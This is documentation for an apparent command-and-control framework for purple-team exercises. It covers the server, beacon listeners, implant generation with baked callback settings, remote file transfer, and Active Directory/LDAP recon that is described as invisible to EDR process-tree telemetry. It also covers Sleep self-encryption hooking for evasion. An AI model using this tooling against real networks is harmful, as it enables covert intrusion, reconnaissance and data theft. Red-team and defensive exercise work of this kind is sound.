# Management server

The management server (`server/taranis_server.py`) is the operator console:
it accepts connections from any number of agents and provides an interactive
CLI to run bytecode on them. Internally it is split by domain (all under
`server/`): `taranis_core.py` (agent protocol + shared state),
`taranis_console.py` (the console commands), `taranis_ctl.py` (the control
socket for remote clients), `taranis_beacon.py` (HTTP(S) beacon listeners,
used by `taranis_listen.py`), `taranis_listen.py` (dynamic listeners),
`taranis_commands.py` (listen/bake/db), `taranis_db.py` (the sqlite state
store); `taranis_server.py` wires them together and stays the entry point.
The same
900-line file-size cap as the rest of the codebase applies (see
`docs/architecture.md`).

## Start

Nothing is preconfigured at startup: the server does not require choosing a
port in advance. The usual way to run it is headless with a control socket:

```sh
python3 server/taranis_server.py --ctl 9000 --headless
python3 server/taranis_client.py -p 9000    # operator attaches from anywhere
```

then listeners are opened at runtime with `listen open ...` (see below). The
legacy one-shot form still works (`--port 9001` opens a TCP listener
immediately, same for `--http-port` / `--tls-port`).

Each connecting agent appears with an incremental id and the platform it
announces (`HELLO linux` / `HELLO windows`).

## Local state database (sqlite)

The server keeps its state in a local sqlite file (`taranis_state.db` in the
working directory, or `--db PATH`; `--db off` disables it):

- `agents`: every agent session seen (address, platform, transport, beacon
  identity, first/last seen)
- `jobs`: per-session job history with the captured output (capped per job)
- `listeners`: the open listeners, so a restarted server reopens them
  automatically (`--no-restore` opts out)
- `events`: notable server events

`db` shows the counts; any sqlite3 client reads the file while the server
runs (WAL mode).

## Dynamic listeners

```sh
listen                              # list what is open
listen open tcp 9001                # agents connect over raw TCP
listen open http 8080               # HTTP beacon transport
listen open https 8443              # HTTPS beacons (self-signed cert unless
                                    # cert=<pem> key=<pem> is given)
listen close 9001                   # close and forget from the state db
```

The same listener can be closed and reopened on the fly (the close/rebind
window of a few hundred ms is retried automatically). Open listeners are
remembered in the state database and reopened on the next server start, so
the deployment survives a crash or a restart.

## Deploy a preconfigured agent: bake

`bake` generates an agent for a target with a baked C2 profile, from the
client or the local console (the artifacts land on the machine that asked):

```sh
bake linux host=10.0.0.5 port=9001 transport=http poll=900 jitter=200
bake win    host=10.0.0.5 port=9001 transport=https
bake linux format=bc host=10.0.0.5 port=9001     # bytecode only, instant
```

- `format=bc` (with `format=exe`, the default): the configured agent
  bytecode, ready to run under any existing `mbc` runner.
- `format=exe`: a full self-contained `mbc` binary with the agent embedded
  (BCVM_EMBED_PAYLOAD): run it with no arguments and the baked agent starts
  itself. `win`/`win64` cross-compiles through the mingw toolchain.
- options: `host`, `port`, `transport`, `poll`, `jitter`, `link_port`,
  `link_host` - all baked into the agent source defaults at compile time
  (same mechanism as `tools/embed_build.sh`).

The command compiles the agent, launches the release build and reports the
artifacts; through the operator client every artifact is fetched back
automatically (the exe lands in the client's working directory).

## Headless operation and the remote operator client

The server and its console are separable. Running with `--ctl PORT` opens a
TCP **control socket** that speaks the exact same command language as the
interactive console, and `--headless` drops the local console entirely:

```sh
# On the server host (or anywhere reachable):
python3 server/taranis_server.py --port 9001 --ctl 9000 --headless
```

Operators then attach from their workstation with the client:

```sh
python3 server/taranis_client.py --host <server> --port 9000
```

The client is a thin, dependency-free REPL (readline, history, TAB
completion). Unknown commands are forwarded verbatim, so the full command
set (including `c2`, `ldap`, `vm hooks`, ...) keeps working through it.

What the client adds on top of plain forwarding:

- **Local files**: `runbc`/`bgbc` referencing a file on the operator machine
  are pushed to the server first (`_pushmod` control verb), then dispatched,
  so TLG sources compiled server-side and `.bc` files both travel. The same
  applies to `upload` (local source), while `download` stages the file
  server-side, pulls it back (`_fetchmod`) and writes it locally.
- **Scripted mode**: `taranis_client.py -c "agents" -c "use 1" -c "pwd"`
  runs commands and exits, so the whole client is pipeable/scriptable.

Notes:

- One control connection owns one console session (`use` state, job
  tab): several operators can be attached at once, each with their own
  session, but two sessions following the same agent compete for its
  output stream. The intended use is one operator per agent.
- Colors come from the server's own terminal detection: attached to a
  headless server the client receives plain text and strips ANSI when its
  own stdout is not a terminal.
- The control protocol is line-oriented with SMTP-style framing:
  response lines starting with `.` are escaped as `..`, and every response
  ends with a lone `.` line, so arbitrary command output cannot be confused
  with protocol markers.

## CLI basics

- `agents`: list connected agents (the current session is marked `*`)
- `use [id]`: enter an agent session (`use` alone picks the first agent)
- `back`: leave the session
- `jobs`: list the session's jobs (color-coded by state)
- `fg <job_id>`: stream job output until it completes (prints elapsed time,
  and stops instead of hanging if the agent disconnects mid-follow)
- `last`: re-run the previous dispatching command verbatim
- `exit`: quit (EOF / Ctrl-D also quits)

### Console conveniences

- **readline** line editing with persistent history (`~/.taranis_history`)
  when stdin is a terminal.
- **An empty line is a no-op** (`last` re-runs the previous command on demand).
- **Unknown commands get a "did you mean" hint** instead of a flat error.
- **Colored output** (agent line, job states, errors), automatically disabled
  when stdout is not a terminal or `NO_COLOR` is set.
- The prompt shows the selected agent and its platform:
  `taranis(1·linux)>`.

## Running bytecode

- `runbc <module> [args...]`: send a module and follow its output
- `bgbc <module> [args...]`: send in background (`fg <id>` to follow later)

`<module>` accepts, in resolution order:

1. a file path as given (`.bc`, `.tlg`, legacy `.mbc1`)
2. a local path with an implied extension (`sysinfo` -> `./sysinfo.bc`)
3. a bare **wrappers/** name (`runbc sysinfo`, `runbc fs_list /etc`)
4. through the client: names previously pushed by the operator client
   (remote `.tlg`/`.bc` files land in the server's push dir)

TAB-completion offers wrapper names and local module paths. Positional
arguments are forwarded to the running module and are readable through
`ARGC` / `ARGV` / `ARGV_INT` (or the TLG `args.*` pseudo-module).

When a `.tlg` path is given, the server compiles it **in-process** into the
job namespace (`--proc-id-base 3000 --helper-base 6000`, globals base 0),
so imported modules are isolated from the agent's own procedure and global
slots (see `docs/agent.md`, `docs/system_procs.md`). Compilation errors are
reported with their source location, for example:

```
tlg compilation failed: line 3, col 18: syntax error: invalid syntax
```

so a broken payload is a one-line fix, not a subprocess traceback.

When you send a pre-compiled `.bc`, compile it with the same flags or with
the `wrappers/build.sh` script; the "Gotcha" is proc id collisions with the
agent (documented in `system_procs.md`).

Every job prints a one-line header (`[job 3] sysinfo /etc ...`) and the
foreground commands end with a completion marker including the elapsed
time (`[job 3 done in 0.4s]`).

## Builtins (pwd/cd/ls/upload/download/fs)

These commands compile templates on the fly from:

- `agents/builtins/linux/`
- `agents/builtins/win/`

The template directory is chosen from the agent platform. Templates are
plain TLG sources with `__PLACEHOLDER__` tokens (e.g. `__PATH__`,
`__DATA_HEX__`).

| command | effect |
|---|---|
| `pwd` | print agent working directory |
| `cd <path>` | change agent working directory |
| `ls [path]` | list a directory on the agent |
| `upload <local> <remote>` | send a local file to the agent |
| `download <remote> <local>` | fetch a file from the agent (via `__BINHEX__` framing) |
| `fs on [root]` / `fs off` | toggle agent filesystem policy at runtime (sets a policy `FSRT` jail when a root is given) |
| `cat <path>` | dump a whole file from the agent |
| `grep <pattern> <path>` | remote file grep (agent-side `RE_MATCH`, zero fork) |
| `id` | agent user identity (uid/gid on Linux, `GetUserNameW` on Windows) |
| `uptime` | uptime and load average (/proc on Linux, `GetTickCount64` on Windows) |
| `netstat` | TCP table (/proc on Linux, `GetExtendedTcpTable` on Windows) |
| `modules` | loaded shared libraries of the agent process |

Paths may be quoted; both `upload` and `download` parse their arguments
with shell-like rules.

## Directory / DNS recon builtins (purple)

Three more templates do directory and DNS reconnaissance with the same
zero-process discipline: the agent never forks, it only opens sockets and
reads APIs/config files, so EDR process-tree telemetry sees nothing.

| command | effect |
|---|---|
| `dns <name> [a\|srv] [server]` | raw UDP DNS query via FFI (A or SRV). The nameserver comes from the OS config unless given. |
| `ad [what] [arg]` | Active Directory recon: `dc` (DsGetDcName), `users`/`groups`/`localgroups`/`shares`/`sessions` (NetApi32), `user <name>`. On Linux: the host's own join inventory (kerberos realm, KDCs, sssd, samba) from plain files. |
| `ldap <base> [<filter>] [host=<h:port>] [bind=<dn>] [pass=<pw>]` | free LDAP search via raw libldap FFI. Anonymous when no bind is given. |
| `vm [stat\|procs\|globals\|mem\|socks\|cfg\|ffi\|hooks\|all]` | live introspection of the agent's own VM (`VM_INTROSPECT` hostcall, zero fork): stack/frame depth, loaded procs, non-nil globals, MEM handles, open sockets, the live config store, resolved FFI symbols, and installed FFI dispatch hooks. Default: `stat`. Debug a beacon that has been up for days, leak-check handles after an exercise. |

Typical purple exercise against a domain:

```
dns _ldap._tcp.dc._msdcs.corp.local srv  # locate the DCs
dns _kerberos._tcp.corp.local srv                                  # KDC service records
ad dc corp.local                                                    # DC + forest + sites
ad users dc01.corp.local                                            # domain account names
ad sessions                                                         # who is connected right now
ldap ou=people,dc=corp,dc=local "(objectClass=inetOrgPerson)" \
    host=dc01.corp.local bind=user@corp pass=...                   # directory sweep
```

An OpenLDAP test server (for exercising `ldap` without a domain) can be
stood up with docker:

```
docker run -d --name mbc-ldap -p 3890:389 \
  --env LDAP_DOMAIN="corp.purple" --env LDAP_ADMIN_PASSWORD="admin123" osixia/openldap
```

`ldap dc=corp,dc=purple host=127.0.0.1:3890 bind=cn=admin,dc=corp,dc=purple pass=admin123`
then lists the seeded tree. The e2e test suite detects this server and
checks the builtin against it.

## Userland hooking from the console (purple)

The engine can redirect its own `ffi.call` targets to bytecode procs at
runtime (`HOOK_INSTALL` hostcall) - the sleep-obfuscation and API-rewrite
patterns, straight from jobs. Ship the hook logic as a payload:

```
runbc hook_sleep_encrypt.tlg   # payload hooks Sleep, self-encrypts during waits
vm hooks                        # confirm it is installed (symbol -> proc, depth)
```

Ready-made payloads live in `examples/lang_v1_hook_*.tlg` (getpid rewrite,
Sleep self-encryption, CreateRemoteThread deny-and-log). The hook only
affects calls issued from the agent's own VM through the FFI layer - no
LD_PRELOAD, no binary patching, nothing touched on disk. `vm hooks` lists
what is live; the `__orig.<symbol>` alias lets the hook proc chain to the
untouched native function whenever it wants.

## Autocomplete

The CLI provides tab completion for `.bc`/`.tlg` paths in `runbc`/`bgbc` and
for local paths in `upload`/`download`. Through the operator client, TAB
completes the same command surface remotely: the client sends the cursor
position to the server (`_comp` control verb), so server-side candidates
(wrapper names, agent ids for `use`, `c2`/`vm`/`ad` arguments, ...) are
offered right next to the local path candidates it computes itself.

## Multiple agents

All agents stay connected simultaneously; `use <id>` switches the console
target. Jobs are queued per agent; output from any session's background jobs
is printed opportunistically while you are in that session.

## Notes

- The console blocks in `fg` until the job reports `DONE`; the agent always
  sends `DONE` (even for failing jobs) so a crashed job never wedges the
  console (see `agent.md`).
- For quick local testing of the whole stack (including file transfers),
  run `python3 tools/test_taranis_e2e.py`.
